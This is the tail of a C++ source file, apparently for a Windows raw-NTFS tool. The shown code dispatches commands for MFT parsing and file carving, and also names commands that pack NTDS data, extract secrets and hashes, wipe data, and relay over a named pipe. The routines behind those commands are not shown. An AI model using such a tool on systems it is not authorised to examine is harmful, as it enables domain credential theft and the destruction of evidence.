        wprintf(L"%llu,%ls,%llu,%llu,0x%04x,%d,%d\n", (unsigned long long)h.recno,
                h.name.c_str(), (unsigned long long)h.parent_ref,
                (unsigned long long)h.real_size, h.flags, h.is_directory ? 1 : 0,
                h.in_use ? 1 : 0);
    }
    return 0;
}

static int cmd_mft_deleted(Session& s, int argc, wchar_t** argv) {
    uint64_t maxr = 50000;
    if (const wchar_t* m = get_opt(argc, argv, L"--max"))
        maxr = _wcstoui64(m, nullptr, 0);
    std::vector<MftNameHit> hits;
    if (!mft_list_deleted(s.vol, hits, maxr)) return 5;
    wprintf(L"recno,name,parent,size,dir\n");
    for (auto& h : hits) {
        wprintf(L"%llu,%ls,%llu,%llu,%d\n", (unsigned long long)h.recno, h.name.c_str(),
                (unsigned long long)h.parent_ref, (unsigned long long)h.real_size,
                h.is_directory ? 1 : 0);
    }
    return 0;
}

static int cmd_mft_path(Session& s, int argc, wchar_t** argv) {
    const wchar_t* recnos = get_opt(argc, argv, L"--recno");
    if (!recnos) {
        fprintf(stderr, "[-] mft path requires --recno\n");
        return 1;
    }
    uint64_t recno = _wcstoui64(recnos, nullptr, 0);
    std::wstring path;
    if (!rebuild_path(s.vol, recno, path)) return 5;
    wprintf(L"%ls\n", path.c_str());
    return 0;
}

static void apply_global_flags(int argc, wchar_t** argv) {
    if (has_flag(argc, argv, L"--quiet") || has_flag(argc, argv, L"-q"))
        g_ho_log = 0;
    if (has_flag(argc, argv, L"--verbose") || has_flag(argc, argv, L"-v"))
        g_ho_log = 2;
    if (const wchar_t* d = get_opt(argc, argv, L"--delay-ms"))
        g_ho_delay_ms = (uint32_t)_wtoi(d);
    if (const wchar_t* c = get_opt(argc, argv, L"--max-chunk"))
        g_ho_max_read_chunk = (uint32_t)_wtoi(c);
}

static int run_ops(Session& s, int argc, wchar_t** argv) {
    if (argc < 1) return 1;
    if (eq(argv[0], L"info")) return cmd_info(s);
    if (eq(argv[0], L"file")) return cmd_file(s, argc, argv);
    if (eq(argv[0], L"ls")) return cmd_ls(s, argc, argv);
    if (eq(argv[0], L"bitmap")) return cmd_bitmap(s, argc, argv);
    if (eq(argv[0], L"carve")) return cmd_carve(s, argc, argv);
    if (eq(argv[0], L"usn")) return cmd_usn(s, argc, argv);
    if (eq(argv[0], L"meta")) return cmd_meta(s, argc, argv);
    if (eq(argv[0], L"grab")) {
        if (argc < 2 || !eq(argv[1], L"local")) {
            fprintf(stderr, "[-] grab local --volume <vol> --out <dir> [--show-hashes]\n");
            return 1;
        }
        return cmd_grab_local(s, argc, argv);
    }
    if (eq(argv[0], L"pack")) {
        if (argc < 2) {
            fprintf(stderr, "[-] pack local|ntds|collect\n");
            return 1;
        }
        if (eq(argv[1], L"local")) return cmd_pack_local(s, argc, argv);
        if (eq(argv[1], L"ntds")) return cmd_pack_ntds(s, argc, argv);
        if (eq(argv[1], L"collect")) return cmd_pack_collect(s, argc, argv);
        fprintf(stderr, "[-] pack local|ntds|collect\n");
        return 1;
    }
    if (eq(argv[0], L"mft")) {
        if (argc < 2) {
            fprintf(stderr, "[-] mft find|list|path|deleted\n");
            return 1;
        }
        if (eq(argv[1], L"find")) return cmd_mft_find(s, argc, argv);
        if (eq(argv[1], L"list")) return cmd_mft_list(s, argc, argv);
        if (eq(argv[1], L"path")) return cmd_mft_path(s, argc, argv);
        if (eq(argv[1], L"deleted")) return cmd_mft_deleted(s, argc, argv);
        fprintf(stderr, "[-] unknown mft subcommand\n");
        return 1;
    }
    fwprintf(stderr, L"[-] unknown command: %ls\n", argv[0]);
    return 1;
}

int wmain(int argc, wchar_t** argv) {
    banner();
    if (argc < 2) {
        usage(argv[0]);
        return 1;
    }
    apply_global_flags(argc, argv);

    if (eq(argv[1], L"disk")) {
        if (argc >= 3 && eq(argv[2], L"list"))
            return cmd_disk_list(argc, argv);
        fprintf(stderr, "[-] disk list --device|--image <path>\n");
        return 1;
    }

    // Offline commands (no volume) — pass argv slice starting at subcommand
    if (eq(argv[1], L"secrets")) return cmd_secrets(argc - 1, argv + 1);
    if (eq(argv[1], L"hash")) return cmd_hash(argc - 1, argv + 1);
    if (eq(argv[1], L"wipe")) return cmd_wipe(argc - 1, argv + 1);

    if (eq(argv[1], L"chain")) {
        if (has_flag(argc, argv, L"--server")) {
            const wchar_t* vol = nullptr;
            bool persistent = has_flag(argc, argv, L"--persistent");
            for (int i = 2; i < argc; ++i) {
                if (eq(argv[i], L"--server") && i + 1 < argc) {
                    vol = argv[i + 1];
                    break;
                }
            }
            if (!vol) {
                fprintf(stderr, "[-] chain --server <volume>\n");
                return 1;
            }
            return pipe_server_run(vol, persistent) ? 0 : 2;
        }
        if (has_flag(argc, argv, L"--client")) {
            const wchar_t* vol = get_opt(argc, argv, L"--volume");
            if (!vol) {
                fprintf(stderr, "[-] chain --client requires --volume\n");
                return 1;
            }
            int op = -1;
            for (int i = 2; i < argc; ++i) {
                if (eq(argv[i], L"info") || eq(argv[i], L"file") ||
                    eq(argv[i], L"pack") || eq(argv[i], L"grab") ||
                    eq(argv[i], L"mft") || eq(argv[i], L"ls") ||
                    eq(argv[i], L"bitmap") || eq(argv[i], L"carve") ||
                    eq(argv[i], L"usn") || eq(argv[i], L"meta")) {
                    op = i;
                    break;
                }
            }
            if (op < 0) {
                fprintf(stderr, "[-] chain --client ... <cmd> ...\n");
                return 1;
            }
            Session s;
            if (!s.open_pipe_client(vol)) return 3;
            int rc = run_ops(s, argc - op, argv + op);
            s.close();
            return rc;
        }
        fprintf(stderr, "[-] chain requires --server or --client\n");
        return 1;
    }

    if (eq(argv[1], L"info") || eq(argv[1], L"file") || eq(argv[1], L"pack") ||
        eq(argv[1], L"grab") || eq(argv[1], L"mft") || eq(argv[1], L"ls") ||
        eq(argv[1], L"bitmap") || eq(argv[1], L"carve") || eq(argv[1], L"usn") ||
        eq(argv[1], L"meta")) {
        const wchar_t* src = resolve_source(argc, argv);
        if (!src) {
            fprintf(stderr, "[-] need --volume, --image, or --device\n");
            return 1;
        }
        int part = resolve_part(argc, argv);
        Session s;
        if (!s.open_source(src, part)) return 3;
        int rc = run_ops(s, argc - 1, argv + 1);
        s.close();
        return rc;
    }

    usage(argv[0]);
    return 1;
}
